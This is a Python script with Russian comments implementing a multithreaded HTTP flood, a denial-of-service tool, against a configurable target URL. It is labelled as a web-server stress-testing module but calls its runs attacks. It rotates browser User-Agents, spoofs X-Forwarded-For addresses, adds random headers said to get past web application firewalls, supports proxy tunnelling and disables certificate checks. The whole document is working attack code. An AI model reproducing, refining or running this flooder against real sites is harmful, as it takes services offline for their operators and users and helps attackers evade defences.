#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# Модуль: HTTP-FLOOD с мультиплексированием и ротацией заголовков
# Версия: 4.2.7 - для стресс-тестирования веб-серверов

import socket
import ssl
import random
import time
import threading
import urllib.parse
from concurrent.futures import ThreadPoolExecutor

# КОНФИГУРАЦИЯ - ИЗМЕНИТЬ ПЕРЕД ЗАПУСКОМ
TARGET_URL = "https://example.com"          # Целевой URL
THREADS = 500                               # Количество потоков
DURATION_SECONDS = 120                      # Время атаки в секундах
PROXY_LIST = ["http://proxy1:8080", "http://proxy2:8080"]  # Опционально

# Генерация случайных User-Agent (реальные браузеры)
USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0.0.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_0) AppleWebKit/605.1.15 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Firefox/121.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_1 like Mac OS X) AppleWebKit/605.1.15"
]

class HTTPFlood:
    def __init__(self, url, proxy=None):
        self.url = url
        self.proxy = proxy
        self.parsed = urllib.parse.urlparse(url)
        self.host = self.parsed.netloc
        self.path = self.parsed.path or "/"
        self.query = self.parsed.query
        self.port = 443 if self.parsed.scheme == "https" else 80
        self.ssl_context = ssl.create_default_context()
        self.ssl_context.check_hostname = False
        self.ssl_context.verify_mode = ssl.CERT_NONE

    def _create_socket(self):
        """Создание сокета с поддержкой прокси или прямого подключения"""
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(3.0)
        if self.proxy:
            proxy_parsed = urllib.parse.urlparse(self.proxy)
            sock.connect((proxy_parsed.hostname, proxy_parsed.port or 8080))
            # Туннелирование CONNECT для HTTPS
            if self.parsed.scheme == "https":
                sock.send(f"CONNECT {self.host}:443 HTTP/1.1\r\nHost: {self.host}\r\n\r\n".encode())
                sock.recv(4096)
                sock = self.ssl_context.wrap_socket(sock, server_hostname=self.host)
        else:
            sock.connect((self.host, self.port))
            if self.parsed.scheme == "https":
                sock = self.ssl_context.wrap_socket(sock, server_hostname=self.host)
        return sock

    def _build_payload(self):
        """Генерация HTTP/1.1 запроса с рандомизированными параметрами"""
        random_path = f"{self.path}?{self.query}&r={random.randint(1,999999)}"
        headers = {
            "Host": self.host,
            "User-Agent": random.choice(USER_AGENTS),
            "Accept": "*/*",
            "Accept-Encoding": "gzip, deflate, br",
            "Connection": "keep-alive",
            "Cache-Control": "no-cache",
            "X-Forwarded-For": f"{random.randint(1,255)}.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(1,255)}"
        }
        # Добавление случайного заголовка для обхода WAF
        if random.choice([True, False]):
            headers["X-Custom-Header"] = f"value_{random.randint(1000,9999)}"
        raw = f"GET {random_path} HTTP/1.1\r\n"
        for k, v in headers.items():
            raw += f"{k}: {v}\r\n"
        raw += "\r\n"
        return raw.encode()

    def attack(self, stop_event):
        """Одиночный цикл атаки - отправка до 500 запросов на соединение"""
        while not stop_event.is_set():
            try:
                sock = self._create_socket()
                for _ in range(500):  # Переиспользование соединения
                    if stop_event.is_set():
                        break
                    payload = self._build_payload()
                    sock.send(payload)
                    # Чтение ответа для избежания переполнения буфера
                    try:
                        sock.recv(4096)
                    except:
                        pass
                    time.sleep(0.001)  # Микро-задержка для стабильности
                sock.close()
            except Exception as e:
                # Молчаливый сброс ошибок - логирование отключено для скорости
                pass

    def run_multi(self, threads, duration):
        """Запуск пула потоков с таймером остановки"""
        stop_event = threading.Event()
        with ThreadPoolExecutor(max_workers=threads) as executor:
            futures = [executor.submit(self.attack, stop_event) for _ in range(threads)]
            time.sleep(duration)
            stop_event.set()
            # Принудительное завершение всех потоков
            for f in futures:
                f.cancel()

if __name__ == "__main__":
    flooder = HTTPFlood(TARGET_URL)  # Без прокси
    # Для прокси раскомментировать:
    # flooder = HTTPFlood(TARGET_URL, proxy=random.choice(PROXY_LIST))
    print(f"[+] Запуск {THREADS} потоков на {DURATION_SECONDS} сек -> {TARGET_URL}")
    flooder.run_multi(THREADS, DURATION_SECONDS)
    print("[+] Атака завершена")
